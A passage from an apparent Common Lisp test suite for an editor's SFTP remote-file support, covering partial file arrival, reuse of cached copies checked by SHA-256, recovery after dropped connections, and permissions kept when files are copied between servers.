                                              (let ((reading (find-if (lambda (buffer)
                                                                        (tuatara.buffer:buffer-local buffer
                                                                                                     :remote-reading))
                                                                      tuatara.buffer:*buffers*)))
                                                (and reading
                                                     (true (tuatara.buffer:buffer-local reading :remote-when-read)
                                                           "the place kept for when it has come")
                                                     (progn (release) t)))))
                               (list :until (lambda ()
                                              (let ((buffer (remote-buffer-of name)))
                                                (and buffer (= offset (tuatara.buffer:buffer-point buffer)))))))))
        (dolist (bookmark (tuatara.defaults::bookmark-names))
          (tuatara.defaults::state-list-drop tuatara.defaults::*bookmarks* (list bookmark)))))))

(defun arrival-frontend ()
  "The fake frontend of the editor running."
  (tuatara.command::frame-frontend (tuatara.command::editor-frame tuatara.command:*editor*)))

(define-test (remote-files piece-wanted-after-a-hole)
  ;; at the end of what is missing before it, a window wants the piece it looks at, or what follows; at the end of the
  ;; file, the last piece
  (let* ((piece tuatara.defaults::+sftp-piece+)
         (arrival (tuatara.defaults::make-arrival (* 50 piece))))
    (flet ((wanted (position) (tuatara.defaults::remote-wanted-stretch arrival position)))
      (tuatara.defaults::arrival-add arrival (* 2 piece) (* 4 piece))
      (is equal (cons (* 4 piece) (+ (* 4 piece) tuatara.defaults::+remote-first-part+)) (wanted (* 2 piece)))
      (is equal (cons (* 49 piece) (* 50 piece)) (wanted (* 50 piece)))
      (is equal (cons piece (* 2 piece)) (wanted (1+ piece)))
      ;; what is there and after it here: the piece before
      (tuatara.defaults::arrival-add arrival (* 4 piece) (* 50 piece))
      (is equal (cons piece (* 2 piece)) (wanted (* 2 piece)))
      (false (wanted (* 3 piece))))))

(define-test (remote-files saved-as-a-file-here-is-one)
  ;; a file there saved as a file here is a file here from then on: read again from the disk, and its copy let go
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (put-file (merge-pathnames "a.txt" dir) "hello")
        (let ((name (format nil "/ssh:box:~aa.txt" (namestring dir)))
              (here (concatenate 'string (tuatara.io:native dir) "here.txt")))
          (unwind-protect
               (let ((editor (nth-value 1 (remote-session (visit-keys name)
                                                          (list :until (lambda () (remote-buffer-of name)))
                                                          (format nil "C-x C-w C-a C-k ~a RET" (typed-keys here))
                                                          (list :until (lambda () (probe-file here)))))))
                 (let* ((tuatara.command:*editor* editor)
                        (buffer (tuatara.defaults::buffer-visiting here)))
                   (tuatara.runtime:wait-until (lambda () (not (tuatara.io:saving-p buffer))) 20)
                   (tuatara.runtime:take-in-jobs (constantly t))
                   (false (tuatara.defaults::buffer-remote buffer))
                   (is equal '() (tuatara.defaults::cache-directories-used-by buffer))
                   (put-file here "changed here")
                   (tuatara.defaults::reload-buffer buffer)
                   (is string= "changed here" (tuatara.buffer:buffer-string buffer))
                   (tuatara.buffer:kill-buffer buffer)))
            (kill-remote-buffers))))))

(define-test (remote-files long-name-copied-here)
  ;; a file whose name is as long as a name may be is copied from another machine
  (is = 255 (tuatara.text:string-octet-length
             (tuatara.io:part-name (make-string 200 :initial-element (code-char 233)) "1abc")))
  (is string= ".a.txt.7.part" (tuatara.io:part-name "a.txt" 7))
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((name (make-string 255 :initial-element #\n)) (to (concatenate 'string (tuatara.io:native dir) "to/")))
          (put-file (concatenate 'string (tuatara.io:native dir) name) "x")
          (ensure-directories-exist to)
          (tuatara.defaults::remote-copy-down (format nil "/ssh:box:~a~a" (tuatara.io:native dir) name)
                                              (concatenate 'string to name))
          (is string= "x" (alexandria:read-file-into-string (concatenate 'string to name)))))))

(define-test (remote-files mode-kept-between-two-servers)
  ;; a file copied from one machine to another is made there with its permissions, less those that run it as another
  ;; user and the umask there, the stand-in's 077
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((script (concatenate 'string (tuatara.io:native dir) "run.sh"))
              (copy (concatenate 'string (tuatara.io:native dir) "copy.sh")))
          (put-file script "#!/bin/sh")
          (sb-posix:chmod script #o4755)
          (tuatara.defaults::remote-copy-file (concatenate 'string "/ssh:box:" script)
                                              (concatenate 'string "/ssh:other:" copy))
          (is = #o700 (logand #o7777 (sb-posix:stat-mode (sb-posix:stat copy))))))))

(define-test (remote-files arrival-order-of-pieces)
  ;; what a window wants first, then the start, then the end, then on from the start
  (let* ((piece tuatara.defaults::+sftp-piece+)
         (size (* 200 piece))
         (arrival (tuatara.defaults::make-arrival size)))
    (setf (tuatara.defaults::arrival-end arrival) size)
    (is = 0 (tuatara.defaults::arrival-next arrival '()))
    (is = piece (tuatara.defaults::arrival-next arrival (list 0)) "not one asked already")
    (tuatara.defaults::arrival-add arrival 0 tuatara.defaults::+remote-first-part+)
    (is = (- size tuatara.text:+kept-ends+) (* piece (floor (tuatara.defaults::arrival-next arrival '()) piece))
        "the end after the start")
    (setf (tuatara.defaults::arrival-wanted arrival) (cons (* 100 piece) (* 101 piece)))
    (is = (* 100 piece) (tuatara.defaults::arrival-next arrival '()) "a window's wish first")
    (setf (tuatara.defaults::arrival-wanted arrival) nil)
    (tuatara.defaults::arrival-add arrival (- size tuatara.text:+kept-ends+) size)
    (is = tuatara.defaults::+remote-first-part+ (tuatara.defaults::arrival-next arrival '()) "then on from the start")
    (is equal (list (cons tuatara.defaults::+remote-first-part+ (- size tuatara.text:+kept-ends+)))
        (tuatara.defaults::arrival-holes arrival))
    (tuatara.defaults::arrival-add arrival 0 size)
    (true (tuatara.defaults::arrival-complete-p arrival))
    (false (tuatara.defaults::arrival-next arrival '()))
    (false (tuatara.defaults::arrival-holes arrival)))
  ;; opening stops after the start and the last piece; the middle waits
  (let* ((piece tuatara.defaults::+sftp-piece+)
         (size (* 200 piece))
         (arrival (tuatara.defaults::make-arrival size :opening t)))
    (setf (tuatara.defaults::arrival-end arrival) size)
    (tuatara.defaults::arrival-add arrival 0 tuatara.defaults::+remote-first-part+)
    (is = (- size tuatara.defaults::+remote-tail-opening+) (tuatara.defaults::arrival-next arrival '()))
    (tuatara.defaults::arrival-add arrival (- size tuatara.defaults::+remote-tail-opening+) size)
    (false (tuatara.defaults::arrival-next arrival '()) "enough to open"))
  ;; a size no copy could be mapped at is refused before anything is made of it
  (fail (tuatara.defaults::remote-early-p (ash 1 47) nil) 'tuatara.runtime:refusal))

(define-test (remote-files large-file-shown-before-it-has-all-come)
  ;; the buffer opens with the first part and the end; the rest shows as on its way, then fills in,
  ;; read-only and unsaved meanwhile, the copy the whole size from the start, and whole at the end
  (let ((seen-first nil) (tuatara-user:*auto-save-directory* nil))
    (with-arrival-held (dir name release)
      ;; changes to it not sent, as of a session before
      (setf tuatara-user:*auto-save-directory* (concatenate 'string (namestring dir) "copies/"))
      (tuatara.io:ensure-private-directory (tuatara.defaults::auto-save-directory))
      (tuatara.defaults::write-auto-save (tuatara.text:string->rope "found") name
                                         (tuatara.defaults::auto-save-path name))
      (remote-session (visit-keys name)
                      (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                (and buffer (tuatara.defaults::remote-file-arrival
                                                             (tuatara.defaults::buffer-remote buffer))))))
                      (list :until (lambda ()
                                     (false (search "a.log has changes auto-saved" (messages-since-step))
                                            "told of only once it has all come")
                                     (let* ((f (arrival-frontend)) (buffer (remote-buffer-of name)))
                                       (setf seen-first (tuatara.frontend.fake:fake-frame-showing f "line 000003"))
                                       (false (search "arriving" (tuatara.frontend.fake:fake-screen-line f 18))
                                              "while it arrives, only the sign P")
                                       (is = (length (arrival-numbered-text 90000)) (sb-posix:stat-size (sb-posix:stat (tuatara.io:native (tuatara.buffer:buffer-file buffer))))
                                           "the copy its full size at once")
                                       (true (tuatara.buffer:buffer-read-only-p buffer))
                                       (false (tuatara.buffer:buffer-indexed-p buffer) "lines not counted yet")
                                       t)))
                      "M->" "C-x C-s"
                      (list :until (lambda ()
                                     (true (search "still arriving" (messages-since-step)) "a save refused, saying so")
                                     (true (tuatara.frontend.fake:fake-frame-showing (arrival-frontend) "line 089999")
                                           "the last lines shown, read before the middle")
                                     t))
                      ;; found where it has come; not gone looking for through what has not
                      "M-<" "C-s l i n e" "C-g" "M-<" "C-s z z z z z"
                      (list :until (lambda ()
                                     (true (search "has not arrived" (messages-since-step)) "search refused meanwhile")
                                     (release)
                                     t))
                      "C-g"
                      (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                (and buffer (null (tuatara.defaults::remote-file-arrival
                                                                   (tuatara.defaults::buffer-remote buffer))))))
                            120)
                      (list :until (lambda () (search "a.log has changes auto-saved" (messages-since-step))))
                      (list :until (lambda () (tuatara.buffer:buffer-indexed-p (remote-buffer-of name))) 120)
                      ;; saved as a file read whole is
                      "M->" "x" "C-x C-s"
                      (list :until (lambda () (uiop:string-suffix-p (file-text (concatenate 'string (namestring dir) "a.log")) "x"))
                            60))
      (let* ((buffer (remote-buffer-of name)))
        (true seen-first "the first part shown before the end")
        (is string= (concatenate 'string (arrival-numbered-text 90000) "x") (tuatara.buffer:buffer-string buffer))
        (false (tuatara.buffer:buffer-read-only-p buffer) "editable once all has come")
        (is = 90001 (tuatara.buffer:buffer-line-count buffer))))))

(define-test (remote-files arrival-kept-when-it-fails)
  ;; the connection lost mid-way: what came stays readable, marked incomplete, never saved, read again in full
  (with-arrival-held (dir name release)
    (let ((after nil))
      (remote-session (visit-keys name)
                      (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                (and buffer (tuatara.defaults::remote-file-arrival
                                                             (tuatara.defaults::buffer-remote buffer))))))
                      ;; the server goes while the transfer is held
                      (list :until (lambda ()
                                     (sb-alien:alien-funcall
                                      (sb-alien:extern-alien "shutdown"
                                                             (function sb-alien:int sb-alien:int sb-alien:int))
                                      (tuatara.defaults::sftp-link-fd (tuatara.defaults::sftp-link "box")) 2)
                                     (release)
                                     t))
                      (list :until (lambda () (null (tuatara.runtime:jobs-of (remote-buffer-of name) :running t))))
                      "C-x C-s"
                      (list :until (lambda ()
                                     (setf after (messages-since-step))
                                     (setf tuatara.defaults::*arrival-hook* nil)
                                     t)))
      (let ((buffer (remote-buffer-of name)))
        (true (tuatara.defaults::remote-file-arrival (tuatara.defaults::buffer-remote buffer)) "marked incomplete")
        (true (search "only part of it arrived" after) "never saved")
        (true (tuatara.buffer:buffer-read-only-p buffer))))))

(define-test (remote-files killing-stops-the-arrival)
  ;; the buffer killed: its job ends, and the copy stays in the cache with what came noted
  (with-arrival-held (dir name release)
    (let (copy)
      (remote-session (visit-keys name)
                      (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                (when (and buffer (tuatara.defaults::remote-file-arrival
                                                                   (tuatara.defaults::buffer-remote buffer)))
                                                  (setf copy (tuatara.io:native (tuatara.buffer:buffer-file buffer)))
                                                  t))))
                      (list :until (lambda () (tuatara.buffer:kill-buffer (remote-buffer-of name)) t))
                      (list :until (lambda ()
                                     (notany (lambda (job) (typep job 'tuatara.defaults::remote-job))
                                             tuatara.runtime:*jobs*))
                            20))
      (true (probe-file copy) "the copy kept")
      (let ((arrived (getf (tuatara.defaults::read-remote-copy-facts
                            (tuatara.defaults::cache-entry-facts
                             (tuatara.defaults::cache-entry-at (tuatara.io:parent-path copy))))
                           :arrived)))
        (true (and (consp arrived) (plusp (cdr (first arrived)))) "what came noted, to go on from")))))

(define-test (remote-files other-work-on-the-server-goes-on)
  ;; a long transfer leaves the connection to other work between its lots
  (with-arrival-held (dir name release)
    (let (other)
      (remote-session (visit-keys name)
                      (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                (and buffer (tuatara.defaults::remote-file-arrival
                                                             (tuatara.defaults::buffer-remote buffer))))))
                      (list :until (lambda ()
                                     (setf other (tuatara.runtime:make-guarded-thread
                                                  (lambda ()
                                                    (tuatara.defaults::remote-attributes "box" (namestring dir)))
                                                  :name "other work"))
                                     t))
                      ;; the transfer goes on one lot at a time: the other work gets in between them
                      (list :until (lambda ()
                                     (release 1)
                                     (not (sb-thread:thread-alive-p other)))
                            30)
                      (list :until (lambda ()
                                     (release)
                                     (null (tuatara.runtime:jobs-of (remote-buffer-of name) :running t)))
                            60))
      (false (sb-thread:thread-alive-p other) "the other work finished while the transfer went on"))))

(define-test (remote-files place-not-here-asked-for-first)
  ;; going to a place not here shows it as on its way and asks for it first; it fills in when it has come
  (with-arrival-held (dir name release)
    (let ((place (* 2 1024 1024)) saw-way saw-text)
      (remote-session (visit-keys name)
                      (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                (and buffer (tuatara.defaults::remote-file-arrival
                                                             (tuatara.defaults::buffer-remote buffer))))))
                      (list :until (lambda ()
                                     (setf (tuatara.buffer:buffer-point (remote-buffer-of name)) place)
                                     t))
                      (list :until (lambda ()
                                     (setf saw-way
                                           (tuatara.frontend.fake:fake-frame-showing (arrival-frontend) "on its way"))
                                     (let ((arrival (tuatara.defaults::remote-file-arrival
                                                     (tuatara.defaults::buffer-remote (remote-buffer-of name)))))
                                       (and saw-way (tuatara.defaults::arrival-wanted arrival))))
                            60)
                      (list :until (lambda () (release 1) t))
                      (list :until (lambda ()
                                     (let ((arrival (tuatara.defaults::remote-file-arrival
                                                     (tuatara.defaults::buffer-remote (remote-buffer-of name)))))
                                       (null (tuatara.defaults::arrival-absent arrival place (+ place 1) nil))))
                            60)
                      ;; going on from inside the hole goes past it, not an octet at a time
                      (list :until (lambda ()
                                     (setf (tuatara.buffer:buffer-point (remote-buffer-of name)) (- place 1000))
                                     t))
                      "C-f"
                      (list :until (lambda ()
                                     (is = place (tuatara.buffer:buffer-point (remote-buffer-of name))
                                         "C-f past the hole at once")
                                     t))
                      ;; a few lines on from the place, within what came
                      (list :until (lambda ()
                                     (setf (tuatara.buffer:buffer-point (remote-buffer-of name)) (+ place 200))
                                     t))
                      (list :until (lambda ()
                                     (setf saw-text
                                           (tuatara.frontend.fake:fake-frame-showing (arrival-frontend) "line 0635"))
                                     saw-text)
                            60)
                      (list :until (lambda ()
                                     (release)
                                     (null (tuatara.runtime:jobs-of (remote-buffer-of name) :running t)))
                            60))
      (true saw-way "the place not here says so")
      (true saw-text "and fills in once it has come"))))

(define-test (remote-files arrival-stopped-then-read-again)
  ;; stopped by hand: what came stays, marked incomplete; read again, the whole file takes its place
  (with-arrival-held (dir name release)
    (let (stopped generation)
      (remote-session (visit-keys name)
                      (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                (and buffer (tuatara.defaults::remote-file-arrival
                                                             (tuatara.defaults::buffer-remote buffer))))))
                      (list :until (lambda ()
                                     (setf generation (tuatara.defaults::sftp-link-generation
                                                       (tuatara.defaults::sftp-link "box")))
                                     (tuatara.runtime:stop-and-settle
                                      (first (tuatara.runtime:jobs-of (remote-buffer-of name) :running t)))
                                     (is = generation (tuatara.defaults::sftp-link-generation
                                                       (tuatara.defaults::sftp-link "box"))
                                         "a job stopped leaves the connection to others")
                                     t))
                      (list :until (lambda () (null (tuatara.runtime:jobs-of (remote-buffer-of name) :running t))))
                      (list :until (lambda ()
                                     (setf stopped
                                           (tuatara.frontend.fake:fake-frame-showing (arrival-frontend) "incomplete"))
                                     (setf tuatara.defaults::*arrival-hook* nil)
                                     stopped))
                      (format nil "M-x ~a RET" (typed-keys "revert-buffer"))
                      (list :until (lambda ()
                                     (null (tuatara.defaults::remote-file-arrival
                                            (tuatara.defaults::buffer-remote (remote-buffer-of name)))))
                            60))
      (true stopped "the mode line says incomplete")
      (true (search "Going on reading" (tuatara.buffer:buffer-string (tuatara.command::messages-buffer)))
            "read again from where it stopped, the file there unchanged")
      (is string= (arrival-numbered-text 90000) (tuatara.buffer:buffer-string (remote-buffer-of name))))))

(define-test (remote-files kept-copy-used-again)
  ;; visited again once closed, the copy kept in the cache is used while the file there has the size, time, owner
  ;; and permissions it had and the octets compared with it agree, and the echo area says when it was kept; put
  ;; back with its old size and time but other contents, or changed, or being written by another session, it is
  ;; read anew
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "kept.txt"))
               (name (concatenate 'string "/ssh:box:" file))
               (copy nil) (inode nil) (said 0))
          (alexandria:write-string-into-file "first" file)
          (unwind-protect
               (flet ((kept-said () (count-matches "its SHA-256 sum the one the server gives"
                                                   (tuatara.buffer:buffer-string (tuatara.command::messages-buffer))))
                      (visit () (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                        (remote-buffer-of name)))
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                 (setf copy (tuatara.io:native (tuatara.buffer:buffer-file (remote-buffer-of name)))
                       inode (sb-posix:stat-ino (sb-posix:stat copy)))
                 (tuatara.buffer:kill-buffer (remote-buffer-of name))
                 (is string= name (tuatara.defaults::remote-copy-origin copy) "the copy told by where it came from")
                 (setf said (kept-said))
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                 (let ((buffer (remote-buffer-of name)))
                   (is string= copy (tuatara.io:native (tuatara.buffer:buffer-file buffer)) "the same copy")
                   (is = inode (sb-posix:stat-ino (sb-posix:stat copy)) "not written again")
                   (is = (1+ said) (kept-said) "said to be the copy kept")
                   (is string= "first" (tuatara.buffer:buffer-string buffer))
                   (true (search "kept copy from" (tuatara.buffer:buffer-string (tuatara.command::messages-buffer))))
                   (tuatara.buffer:kill-buffer buffer))
                 ;; the same size and time, other contents: told by the octets compared, read anew
                 (let ((then (sb-posix:stat-mtime (sb-posix:stat file))))
                   (alexandria:write-string-into-file "fixed" file :if-exists :supersede)
                   (sb-posix:utimes file then then))
                 (let ((buffer (visit)))
                   (is string= "fixed" (tuatara.buffer:buffer-string buffer) "put back with its time: read anew")
                   (is = (1+ said) (kept-said) "not said to be kept")
                   (setf copy (tuatara.io:native (tuatara.buffer:buffer-file buffer)))
                   (tuatara.buffer:kill-buffer buffer))
                 ;; another session writing that copy: not used
                 (let ((writing (tuatara.io:open-lock-file
                                 (tuatara.io:path-join (tuatara.io:parent-path copy) "writing.lock"))))
                   (unwind-protect
                        (let ((buffer (visit)))
                          (false (equal copy (tuatara.io:native (tuatara.buffer:buffer-file buffer)))
                                 "a copy being written elsewhere not used")
                          (tuatara.buffer:kill-buffer buffer))
                     (sb-posix:close writing)))
                 (alexandria:write-string-into-file "second text" file :if-exists :supersede)
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                 (let ((buffer (remote-buffer-of name)))
                   (is string= "second text" (tuatara.buffer:buffer-string buffer) "changed there: read anew")
                   (is = (1+ said) (kept-said) "not said again")))
            (kill-remote-buffers))))))

(define-test (remote-files copy-named-as-the-files-beside-it)
  ;; a file there with the name of a lock or a mark kept beside its copy here is read, and its copy used again, as
  ;; any other: the copy has another name than those, and the lock is no copy
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (unwind-protect
             (dolist (own '("writing.lock" "in-use.lock" ".tuatara-made"))
               (let* ((file (concatenate 'string (namestring dir) own))
                      (name (concatenate 'string "/ssh:box:" file))
                      (copies '()))
                 (alexandria:write-string-into-file (format nil "text of ~a" own) file)
                 (loop repeat 2
                       do (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                          (let* ((buffer (remote-buffer-of name))
                                 (copy (tuatara.io:native (tuatara.buffer:buffer-file buffer))))
                            (is string= (format nil "text of ~a" own) (tuatara.buffer:buffer-string buffer))
                            (false (string= own (tuatara.io:native-file-name copy)) "~a" copy)
                            (is equal name (tuatara.defaults::remote-copy-origin copy))
                            (push (cons copy (sb-posix:stat-ino (sb-posix:stat copy))) copies)
                            (tuatara.buffer:kill-buffer buffer)))
                 (is equal (first copies) (second copies) "the copy of ~a kept used again" own)))
          (kill-remote-buffers)))))

(define-test (remote-files kept-copy-not-for-evidence)
  ;; a copy kept here never stands in for a file opened safely or held as evidence: the file is read afresh over
  ;; SFTP, and no command is asked of the server to compare the copy with it
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (file (concatenate 'string there "seized.txt"))
               (name (concatenate 'string "/ssh:box:" file))
               (looked (list 0)))
          (alexandria:write-string-into-file "as seized" file)
          (flet ((visit (keys)
                   (remote-session keys (list :until (lambda () (remote-buffer-of name))))
                   (let ((buffer (remote-buffer-of name)))
                     (prog1 (and buffer (tuatara.buffer:buffer-string buffer))
                       (when buffer (tuatara.buffer:kill-buffer buffer))))))
            (unwind-protect
                 (progn
                   (visit (visit-keys name))
                   (dolist (name '(tuatara.defaults::remote-kept-copy tuatara.defaults::server-sum))
                     (sb-int:encapsulate name 'looked (lambda (function &rest arguments)
                                                        (sb-ext:atomic-incf (car looked))
                                                        (apply function arguments))))
                   (is string= "as seized" (visit (concatenate 'string "C-u " (visit-keys name))) "opened safely")
                   (with-evidence-directories ((list (concatenate 'string "/ssh:box:" there)))
                     (is string= "as seized" (visit (visit-keys name)) "evidence"))
                   (is = 0 (car looked) "no kept copy looked at, no sum asked of the server"))
              (dolist (name '(tuatara.defaults::remote-kept-copy tuatara.defaults::server-sum))
                (sb-int:unencapsulate name 'looked))
              (kill-remote-buffers)))))))

(define-test (remote-files kept-copy-compare-failure-reads-afresh)
  ;; the server failing while the kept copy is compared with it: the copy is let go and the file read afresh
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "flaky.txt"))
               (name (concatenate 'string "/ssh:box:" file))
               (copy nil))
          (alexandria:write-string-into-file "kept" file)
          (unwind-protect
               (progn
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                 (setf copy (tuatara.io:native (tuatara.buffer:buffer-file (remote-buffer-of name))))
                 (tuatara.buffer:kill-buffer (remote-buffer-of name))
                 (sb-int:encapsulate 'tuatara.defaults::remote-read-stretches 'failing
                                     (lambda (function host path stretches)
                                       (declare (ignore function host stretches))
                                       (error 'tuatara.io:file-system-error :operation "read" :path path
                                                                            :reason "the server did not answer")))
                 (sb-int:encapsulate 'tuatara.defaults::server-sum 'none
                                     (lambda (function host path)
                                       (declare (ignore function host path))
                                       (values nil "the server did not answer")))
                 (unwind-protect
                      (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                   (sb-int:unencapsulate 'tuatara.defaults::remote-read-stretches 'failing)
                   (sb-int:unencapsulate 'tuatara.defaults::server-sum 'none))
                 (let ((buffer (remote-buffer-of name)))
                   (is string= "kept" (tuatara.buffer:buffer-string buffer) "read afresh")
                   (false (equal copy (tuatara.io:native (tuatara.buffer:buffer-file buffer))) "into a new copy")
                   (false (tuatara.io:path-kind copy :follow nil) "the old copy let go and cleared")))
            (kill-remote-buffers))))))

(define-test (remote-files kept-copy-summed-whole)
  ;; a kept copy is compared whole, by its SHA-256 sum there, before it is used again: a change in the middle,
  ;; the size and time as they were and where no sample falls, has the file read anew
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "image.txt"))
               (name (concatenate 'string "/ssh:box:" file))
               (middle (* 3 512 1024))
               (blocks tuatara.defaults::*remote-sample-blocks*)
               (said 0))
          (alexandria:write-string-into-file (make-string (* 2 middle) :initial-element #\a) file)
          (setf tuatara.defaults::*remote-sample-blocks* 0)
          (unwind-protect
               (flet ((kept-said () (count-matches "kept copy from"
                                                   (tuatara.buffer:buffer-string (tuatara.command::messages-buffer)))))
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                 (tuatara.buffer:kill-buffer (remote-buffer-of name))
                 (setf said (kept-said))
                 (let ((then (sb-posix:stat-mtime (sb-posix:stat file))))
                   (with-open-file (out file :direction :output :if-exists :overwrite)
                     (file-position out middle)
                     (write-char #\b out))
                   (sb-posix:utimes file then then))
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                 (is char= #\b (char (tuatara.buffer:buffer-string (remote-buffer-of name)) middle) "read anew")
                 (is = said (kept-said) "not said to be kept"))
            (setf tuatara.defaults::*remote-sample-blocks* blocks)
            (kill-remote-buffers))))))

(define-test (remote-files kept-copy-sampled-said-so)
  ;; a server that gives no SHA-256 sum: the kept copy is used once its samples agree, and the echo area says how
  ;; much was compared and why no sum, never that the copy was checked whole
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((file (concatenate 'string (namestring dir) "notes.txt"))
               (name (concatenate 'string "/ssh:box:" file))
               (copy nil) (summed 0))
          (alexandria:write-string-into-file "as it was" file)
          (unwind-protect
               (progn
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                 (setf copy (tuatara.io:native (tuatara.buffer:buffer-file (remote-buffer-of name))))
                 (tuatara.buffer:kill-buffer (remote-buffer-of name))
                 (setf summed (count-matches "SHA-256 sum the one"
                                             (tuatara.buffer:buffer-string (tuatara.command::messages-buffer))))
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                 (tuatara.buffer:kill-buffer (remote-buffer-of name))
                 (sb-int:encapsulate 'tuatara.defaults::server-sum 'none
                                     (lambda (function host path)
                                       (declare (ignore function host path))
                                       (values nil "sha256sum is not there")))
                 (unwind-protect
                      (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                   (sb-int:unencapsulate 'tuatara.defaults::server-sum 'none))
                 (is string= copy (tuatara.io:native (tuatara.buffer:buffer-file (remote-buffer-of name))) "used again")
                 (let ((messages (tuatara.buffer:buffer-string (tuatara.command::messages-buffer))))
                   (is = (1+ summed) (count-matches "SHA-256 sum the one" messages) "only the first reuse summed")
                   (true (search "9 B of it compared with the server, which gave no SHA-256 sum: sha256sum is not there"
                                 messages))))
            (kill-remote-buffers))))))

(define-test (remote-files arrival-goes-on-after-a-short-piece)
  ;; going on with a copy that stopped part-way: what came is not asked for again, and the rest of a piece the
  ;; server gave short is asked for, never passed over
  (let* ((piece tuatara.defaults::+sftp-piece+)
         (arrival (tuatara.defaults::make-arrival (* 4 piece) :in-order t)))
    (setf (tuatara.defaults::arrival-end arrival) (* 4 piece)
          (tuatara.defaults::arrival-arrived arrival) (list (cons 0 (+ piece 100))))
    (is = (+ piece 100) (tuatara.defaults::arrival-next arrival '()) "the rest of the short piece first")
    (is = (* 2 piece) (tuatara.defaults::arrival-next arrival (list (+ piece 100))) "then the next piece")
    (loop repeat 8
          for at = (tuatara.defaults::arrival-next arrival '())
          while at
          do (tuatara.defaults::arrival-add arrival at (+ at (tuatara.defaults::arrival-piece-length arrival at))))
    (true (tuatara.defaults::arrival-complete-p arrival) "all of it asked for and come")))

(define-test (remote-files cut-off-read-goes-on)
  ;; the connection lost part of the way and the buffer closed: what came is kept, and the next visit goes on
  ;; from there while the file there is unchanged, the whole file then shown
  (with-arrival-held (dir name release)
    (let (copy)
      (remote-session (visit-keys name)
                      (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                (when (and buffer (tuatara.defaults::remote-file-arrival
                                                                   (tuatara.defaults::buffer-remote buffer)))
                                                  (setf copy (tuatara.io:native (tuatara.buffer:buffer-file buffer)))
                                                  t))))
                      (list :until (lambda ()
                                     (sb-alien:alien-funcall
                                      (sb-alien:extern-alien "shutdown"
                                                             (function sb-alien:int sb-alien:int sb-alien:int))
                                      (tuatara.defaults::sftp-link-fd (tuatara.defaults::sftp-link "box")) 2)
                                     (release)
                                     t))
                      (list :until (lambda () (null (tuatara.runtime:jobs-of (remote-buffer-of name) :running t))))
                      (list :until (lambda () (tuatara.buffer:kill-buffer (remote-buffer-of name)) t)))
      (setf tuatara.defaults::*arrival-hook* nil)
      (let ((arrived (getf (tuatara.defaults::read-remote-copy-facts
                            (tuatara.defaults::cache-entry-facts
                             (tuatara.defaults::cache-entry-at (tuatara.io:parent-path copy))))
                           :arrived)))
        (true (consp arrived) "what came noted"))
      (remote-session (visit-keys name)
                      (list :until (lambda ()
                                     (let ((buffer (remote-buffer-of name)))
                                       (and buffer (null (tuatara.defaults::remote-file-arrival
                                                          (tuatara.defaults::buffer-remote buffer))))))
                            60))
      (true (search "going on from where the last read stopped"
                    (tuatara.buffer:buffer-string (tuatara.command::messages-buffer))))
      (is string= copy (tuatara.io:native (tuatara.buffer:buffer-file (remote-buffer-of name))) "into the same copy")
      (is string= (arrival-numbered-text 90000) (tuatara.buffer:buffer-string (remote-buffer-of name))))))

(define-test (remote-files cut-off-read-not-stitched)
  ;; a read cut off, then the file there put back with its old size and time but other octets in what had come:
  ;; the next visit reads it afresh, never joining the two
  (with-arrival-held (dir name release)
    (let ((file (subseq name (length "/ssh:box:"))))
      (remote-session (visit-keys name)
                      (list :until (lambda () (let ((buffer (remote-buffer-of name)))
                                                (and buffer (tuatara.defaults::remote-file-arrival
                                                             (tuatara.defaults::buffer-remote buffer))))))
                      (list :until (lambda ()
                                     (sb-alien:alien-funcall
                                      (sb-alien:extern-alien "shutdown"
                                                             (function sb-alien:int sb-alien:int sb-alien:int))
                                      (tuatara.defaults::sftp-link-fd (tuatara.defaults::sftp-link "box")) 2)
                                     (release)
                                     t))
                      (list :until (lambda () (null (tuatara.runtime:jobs-of (remote-buffer-of name) :running t))))
                      (list :until (lambda () (tuatara.buffer:kill-buffer (remote-buffer-of name)) t)))
      (setf tuatara.defaults::*arrival-hook* nil)
      (let ((then (sb-posix:stat-mtime (sb-posix:stat file)))
            (text (arrival-numbered-text 90000)))
        (alexandria:write-string-into-file (concatenate 'string "LINE" (subseq text 4)) file :if-exists :supersede)
        (sb-posix:utimes file then then))
      (remote-session (visit-keys name)
                      (list :until (lambda ()
                                     (let ((buffer (remote-buffer-of name)))
